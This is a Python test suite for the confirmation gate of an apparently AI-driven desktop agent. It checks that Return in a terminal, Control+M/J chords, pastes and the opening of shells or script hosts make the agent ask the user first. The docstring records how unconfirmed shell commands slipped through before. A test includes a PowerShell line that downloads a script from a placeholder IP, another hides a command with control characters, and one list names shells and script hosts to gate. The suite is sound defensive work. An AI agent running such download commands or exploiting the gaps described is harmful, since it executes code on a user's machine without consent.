"""A Return into a terminal asks (S1, second security pass).

On Windows a shell command ran without any confirmation: `open "powershell"`
was low risk, the deny list missed most download-and-run spellings, and the
Return floor asked only on a text input or an unknown focus. Windows
Terminal's focused element is UIA Text (role "text"), which is neither, so
with the decider answering low, as its question told it to, the line ran.
Control+M and Control+J, which are Return in a console, skipped the floors
altogether. Some actions already asked for other reasons. Check the terminal
question itself so a generic confirmation cannot satisfy those cases."""

import asyncio
import ntpath

import pytest
from brain_host import as_brain_host

from freefall.commands import Command, parse_line
from freefall.decide.fake import FakeDecider
from freefall.safety.gate import SafetyGate

LOW = {"risk": 0}
WT = {"role": "text", "title": "Windows PowerShell", "program": "WindowsTerminal.exe"}
# What an older Windows client reports for Windows Terminal: no program.
OLD_WT = {"role": "text", "title": "Windows PowerShell"}
# A UIA Text element with no program and no terminal name.
UNREADABLE = {"role": "text", "title": "Untitled"}
ADDRESS_BAR = {"role": "field", "title": "Address and search bar", "program": "msedge.exe"}
SEARCH = {"role": "field", "title": "Search", "id": "urlbar-input"}
COMPOSER = {"role": "field", "title": "Message", "program": "Teams.exe"}
OK_BUTTON = {"role": "button", "title": "OK", "program": "notepad.exe"}


def gate(platform="windows", **kw) -> SafetyGate:
    return SafetyGate(FakeDecider(dict(LOW)), platform=platform, **kw)


def verdicts(g_: SafetyGate, steps):
    """Assess and finalize each (line, assess keywords) in order, as the brain does."""

    async def go():
        out = []
        for raw, kw in steps:
            cmd = raw if isinstance(raw, Command) else parse_line(raw)
            assert hasattr(cmd, "verb"), cmd
            out.append(await g_.finalize(cmd, await g_.assess(cmd, **kw)))
        return out

    return asyncio.run(go())


def one(raw, platform="windows", **kw):
    gate_kw = {k: kw.pop(k) for k in ("confirmations",) if k in kw}
    return verdicts(gate(platform, **gate_kw), [(raw, kw)])[0]


@pytest.fixture(autouse=True)
def _host(monkeypatch):
    as_brain_host(monkeypatch, "windows")


# ----------------------------------------------- 1. a terminal is a gated place
@pytest.mark.parametrize("raw", ["press return", "press enter", "hold return", "press control+m", "press control+j"])
def test_return_into_windows_terminal_asks_at_risk_zero(raw):
    v = one(raw, targets=[WT])
    assert v.action == "confirm" and v.terminal == "WindowsTerminal.exe", v
    assert v.reason.startswith("runs whatever is on the line"), v.reason
    assert "the focused element, a terminal (WindowsTerminal.exe)" in v.reason, v.reason


@pytest.mark.parametrize(
    "program",
    [
        "WindowsTerminal.exe",
        "OpenConsole.exe",
        "conhost.exe",
        "cmd.exe",
        "powershell.exe",
        "pwsh",
        "wsl.exe",
        "bash.exe",
        "mintty.exe",
        "alacritty.exe",
        "wezterm-gui.exe",
        "ConEmu.exe",
        "ConEmu64.exe",
        "Hyper.exe",
        "Tabby.exe",
        "kitty.exe",
        "C:\\Program Files\\Git\\usr\\bin\\mintty.exe",
    ],
)
def test_named_terminal_programs_ask_even_with_confirmations_off(program):
    focus = {"role": "document", "title": "Text Area", "program": program}
    v = one("press return", targets=[focus], confirmations=False)
    assert v.action == "confirm" and f"terminal ({ntpath.basename(program)})" in v.reason, v


@pytest.mark.parametrize("role", ["text", "group", "window", "image", "pane", ""])
def test_a_role_the_gate_cannot_read_asks_on_windows(role):
    # An older client sends no program: Windows Terminal is UIA Text.
    for raw in ("press return", "press control+m", "press control+j"):
        v = one(raw, targets=[{"role": role, "title": "Untitled"}])
        assert v.action == "confirm" and "not a control" in v.reason, v


def test_a_terminal_name_counts_without_a_program():
    # An editor's built-in terminal (VS Code: "Terminal 1, powershell").
    v = one("press return", targets=[{"role": "field", "title": "Terminal 1, powershell", "program": "Code.exe"}])
    assert v.action == "confirm" and "the focused element, a terminal (" in v.reason
    # A button with a terminal word presses; it runs no line.
    v = one("press return", targets=[{"role": "button", "title": "Open Terminal", "program": "Code.exe"}])
    assert v.action == "allow" and not v.terminal


def test_a_terminal_typed_line_break_asks_and_shows_the_line():
    out = verdicts(gate(), [('type "dir "', {}), ('type "Get-Process\\nexit"', {"targets": [WT]})])
    v = out[-1]
    assert v.action == "confirm" and "the focused element, a terminal (" in v.reason
    assert '"dir Get-Process"' in v.reason, v.reason


def test_macos_terminal_apps_and_linux_terminal_roles_count(monkeypatch):
    as_brain_host(monkeypatch, "macos")
    for app in ("com.apple.Terminal", "com.googlecode.iterm2"):
        v = one("press return", platform="macos", targets=[{"role": "AXTextArea", "title": "Text"}], app=app)
        assert v.action == "confirm" and f"terminal (app {app})" in v.reason, v
    as_brain_host(monkeypatch, "linux")
    # The Linux client reports AT-SPI's terminal role (atspi.rs); it ran unasked.
    v = one("press return", platform="linux", targets=[{"role": "terminal", "title": "Text"}])
    assert v.action == "confirm" and "the focused element, a terminal (" in v.reason, v


@pytest.mark.parametrize("role", ["text", "group", "window"])
def test_a_program_cannot_remove_the_terminal_warning_from_a_console_title(role):
    # A generic unknown-control prompt alone would follow the switch.
    focus = {**OLD_WT, "role": role}
    for report in (focus, {**focus, "program": "msedge.exe"}):
        for confirmations in (True, False):
            v = one("press return", confirmations=confirmations, targets=[report])
            assert v.action == "confirm" and "Windows PowerShell" in v.reason, v


def test_a_client_report_only_adds_a_confirmation():
    # And one that claims a terminal makes even an address bar ask.
    v = one("press return", targets=[{**ADDRESS_BAR, "program": "cmd.exe"}])
    assert v.action == "confirm" and v.terminal == "cmd.exe"
    # A report of a terminal next to the brain's planned field still asks.
    v = one("press return", targets=[SEARCH, WT])
    assert v.action == "confirm" and v.terminal


# ----------------------------------------------- confirmations off
def test_a_terminal_return_asks_even_with_confirmations_off():
    for raw in ("press return", "press control+m", 'type "dir\\n"'):
        for focus in (WT, OLD_WT):  # an older client: the terminal's name tells
            v = one(raw, confirmations=False, targets=[focus])
            assert v.action == "confirm" and v.terminal, (raw, focus, v)


def test_confirmations_off_keeps_its_meaning_elsewhere():
    # An unreadable role or an unknown focus follows the switch, as before.
    for targets in ([UNREADABLE], [], [COMPOSER]):
        v = one("press return", confirmations=False, targets=targets)
        assert v.action == "allow" and "(confirmations off)" in v.reason, (targets, v)
    v = one('open "powershell"', confirmations=False)
    assert v.action == "allow" and "(confirmations off)" in v.reason
    # Quit and close still ask.
    assert one("press alt+f4", confirmations=False).action == "confirm"


# ----------------------------------------------- must not regress
@pytest.mark.parametrize("focus", [ADDRESS_BAR, SEARCH, {"role": "AXSearchField", "title": "Search"}])
def test_return_in_an_address_bar_or_search_field_still_runs(monkeypatch, focus):
    platform = "macos" if focus["role"].startswith("AX") else "windows"
    as_brain_host(monkeypatch, platform)
    assert one("press return", platform=platform, targets=[focus]).action == "allow"


def test_one_ordinary_line_into_an_ordinary_field_still_runs():
    out = verdicts(gate(), [('type "hello world"', {"targets": [COMPOSER]})])
    assert out[0].action == "allow", out
    # An ordinary press of a known button runs, as before.
    assert one("press return", targets=[OK_BUTTON]).action == "allow"


# ----------------------------------------------- 2. Control+M and Control+J get Return's floors
@pytest.mark.parametrize("raw", ["press control+m", "press control+j", "press ctrl+shift+m"])
def test_return_chords_get_every_floor(raw):
    # Unknown focus (plain Return asked here, Control+J ran).
    assert one(raw, targets=[]).action == "confirm"
    # A text input where Return may send.
    v = one(raw, targets=[COMPOSER])
    assert v.action == "confirm" and "where Return may send" in v.reason, v
    # A risky name.
    v = one(raw, targets=[{"role": "button", "title": "Send"}])
    assert v.action == "confirm" and v.reason.startswith("target is"), v


def test_a_return_chord_typed_under_a_held_control_gets_the_floors():
    out = verdicts(gate(), [("hold control", {}), ('type "m"', {"targets": []})])
    assert out[-1].action == "confirm", out
    out = verdicts(gate(), [("hold control", {}), ('type "j"', {"targets": [COMPOSER]})])
    assert out[-1].action == "confirm", out


def test_a_return_chord_is_planned_with_the_focus(monkeypatch):
    # The brain hands the gate the focused element for Control+M and
    # Control+J too, as for Return (loop._plan); before, they had none.
    from freefall.brain.loop import Brain

    class B:
        _plan = Brain._plan
        _focused = Brain._focused

        def __init__(self):
            self.gate = gate()
            self._planned_held, self._focus, self._client_stale = set(), None, False
            self._plan_app, self._pointer_at, self._hold_points, self._focus_hint = None, None, {}, None

        def client_focus(self):
            return WT

        def clicks_keep_app(self):
            return False

    for raw in ("press control+m", "press control+j", Command("type", {"text": "dir\x0b"}, 'type "dir"')):
        raw = raw if isinstance(raw, Command) else parse_line(raw)
        assert B()._plan(raw)["targets"] == [WT], raw


# ----------------------------------------------- 3. what the confirmation shows
def test_the_confirmation_shows_the_head_and_tail_of_a_long_line():
    payload = "Write-Host " + "x" * 500 + " ; irm http://203.0.113.5/a.ps1 -OutFile b.txt"
    out = verdicts(gate(), [(f'type "{payload}"', {}), ("press return", {"targets": [WT]})])
    reason = out[-1].reason
    assert "Write-Host xxx" in reason and reason.count("x") < 200
    assert "irm http://203.0.113.5/a.ps1 -OutFile b.txt" in reason  # the end is never hidden
    assert "characters] …" in reason


def test_control_and_format_characters_are_shown_as_escapes():
    typed = Command("type", {"text": "echo safe\u202e\x1b[8m"}, 'type "echo safe"')
    out = verdicts(gate(), [(typed, {}), ("press return", {"targets": [WT]})])
    reason = out[-1].reason
    assert "\u202e" not in reason and "\x1b" not in reason
    assert "\\u202e" in reason and "\\x1b" in reason


@pytest.mark.parametrize(
    "paste", ["press control+v", "press control+shift+v", "click 10 10 right", "click 10 10 middle"]
)
def test_a_paste_since_the_last_return_is_named(paste):
    out = verdicts(
        gate(),
        [('type "echo "', {}), (paste, {}), ("press return", {"targets": [WT]}), ("press return", {"targets": [WT]})],
    )
    assert "pasted" in out[2].reason and "cannot read" in out[2].reason, out[2].reason
    # The Return ended that line: the next one has no paste.
    assert "pasted" not in out[3].reason
    assert "Freefall typed nothing" in out[3].reason


def test_a_paste_typed_as_a_chord_is_named():
    out = verdicts(
        gate(), [("hold control", {}), ('type "v"', {}), ("release control", {}), ("press return", {"targets": [WT]})]
    )
    assert "pasted" in out[-1].reason


def test_the_line_is_read_in_command_order():
    # Assessed together, as streamed lines are: the Return's reason still
    # shows what the line before it typed.
    g_ = gate()

    async def go():
        a, b = parse_line('type "whoami"'), parse_line("press return")
        va, vb = await asyncio.gather(g_.assess(a), g_.assess(b, targets=[WT]))
        await g_.finalize(a, va)
        return await g_.finalize(b, vb)

    assert '"whoami"' in asyncio.run(go()).reason


# ----------------------------------------------- 4. open of a shell, script host or system tool
@pytest.mark.parametrize(
    "name",
    [
        "powershell",
        "PowerShell",
        "terminal",
        "Windows Terminal",
        "cmd",
        "Command Prompt",
        "pwsh",
        "wt",
        "wsl",
        "bash",
        "Git Bash",
        "regedit",
        "Registry Editor",
        "mmc",
        "Task Scheduler",
        "taskschd.msc",
        "wscript",
        "cscript",
        "mshta",
        "Run",
        "cmd.exe",
        "Windows PowerShell ISE",
        "Python 3.13 (64-bit)",
        "Ubuntu",
        "Developer PowerShell for VS 2022",
        "\uff50\uff4f\uff57\uff45\uff52\uff53\uff48\uff45\uff4c\uff4c",
    ],
)
def test_open_of_a_shell_asks_whatever_the_score(name):
    v = one(f'open "{name}"')
    assert v.action == "confirm" and "shell, script host or system tool" in v.reason, (name, v)


@pytest.mark.parametrize(
    "name",
    [
        "notepad",
        "Calculator",
        "Slack",
        "Settings",
        "Microsoft Edge",
        "Documents",
        "Spotify",
        "Running shoes",
        "https://learn.microsoft.com/powershell",
        "Photos",
    ],
)
def test_open_of_an_ordinary_app_or_page_runs(name):
    assert one(f'open "{name}"').action == "allow", name


@pytest.mark.parametrize("keys", ["win", "win+x", "win+e"])
def test_windows_launcher_shortcuts_ask_like_open(keys):
    assert one(f"press {keys}").action == "confirm"
    # Win+X opens a menu whose items open an administrator terminal and the
    # Run box: it asks whatever the switch (S1 review, F2), the other two
    # follow the confirmations switch.
    off = "confirm" if keys == "win+x" else "allow"
    assert one(f"press {keys}", confirmations=False).action == off


def test_windows_launcher_floor_is_specific_to_the_shortcut_and_platform(monkeypatch):
    assert one("hold win").action == "allow"
    assert one("press win+left").action == "allow"
    out = verdicts(gate(), [("hold win", {}), ("press x", {})])
    assert out[-1].action == "confirm"
    out = verdicts(gate(), [("hold win", {}), ('type "e"', {})])
    assert out[-1].action == "confirm"
    as_brain_host(monkeypatch, "macos")
    assert one("press cmd+x", platform="macos").action == "allow"


# ----------------------------------------------- through the server, as a Windows client reports
def test_a_windows_terminal_report_asks_and_shows_the_typed_line(monkeypatch):
    from test_gate_focus_holds import run as replay

    # Typing marks the client's report stale, yet the keys stay in the
    # terminal: the report still tells the gate it is one (Brain._focus_hint).
    ran, asked, _ = replay(monkeypatch, [], 'type "whoami"\npress return\ndone "ok"\n', focus=WT, platform="windows")
    assert len(asked) == 1 and "press return" not in ran, (ran, asked)
    assert "terminal (WindowsTerminal.exe)" in asked[0] and '"whoami"' in asked[0], asked


@pytest.mark.parametrize(
    "paste", ["press control+v", "press control+shift+v", "hold control\npress v\nrelease control"]
)
def test_terminal_question_after_paste_names_the_unreadable_text(monkeypatch, paste):
    from test_gate_focus_holds import run as replay

    # The session has one focus report for the whole batch of commands.
    ran, asked, _ = replay(monkeypatch, [], f'{paste}\npress return\ndone "ok"\n', focus=WT, platform="windows")
    assert len(asked) == 1 and "press return" not in ran
    assert "WindowsTerminal.exe" in asked[0] and "pasted" in asked[0] and "cannot read" in asked[0]


def test_a_click_on_nothing_named_keeps_the_terminal(monkeypatch):
    # The click lands on nothing the brain can name, so keys still go to the
    # terminal as far as the gate knows (S1 review, F4): before, it asked
    # "the focused element is unknown", which confirmations off let run.
    from test_gate_focus_holds import run as replay

    ran, asked, _ = replay(
        monkeypatch, [], 'type "x"\nclick 10 10\npress return\ndone "ok"\n', focus=WT, platform="windows"
    )
    assert len(asked) == 1 and asked[0].startswith('runs the line "x"'), asked
    assert "keys last went to" in asked[0] and "press return" in asked[0], asked


def test_a_fresh_address_bar_report_still_runs_return_on_windows(monkeypatch):
    from test_gate_focus_holds import run as replay

    ran, asked, _ = replay(monkeypatch, [], 'press return\ndone "ok"\n', focus=ADDRESS_BAR, platform="windows")
    assert asked == [] and "press return" in ran, (ran, asked)


def test_a_terminal_return_asks_with_the_risk_check_off_too():
    # risk_check = "off" (config) skips the score, not the rules: like the
    # close shortcuts, a command in a terminal still asks.
    g_ = SafetyGate(None, platform="windows", mode="off")
    assert verdicts(g_, [("press return", {"targets": [WT]})])[0].action == "confirm"
    g_ = SafetyGate(None, platform="windows", mode="off")  # a new session: no terminal remembered
    assert verdicts(g_, [("press return", {"targets": [OK_BUTTON]})])[0].action == "allow"
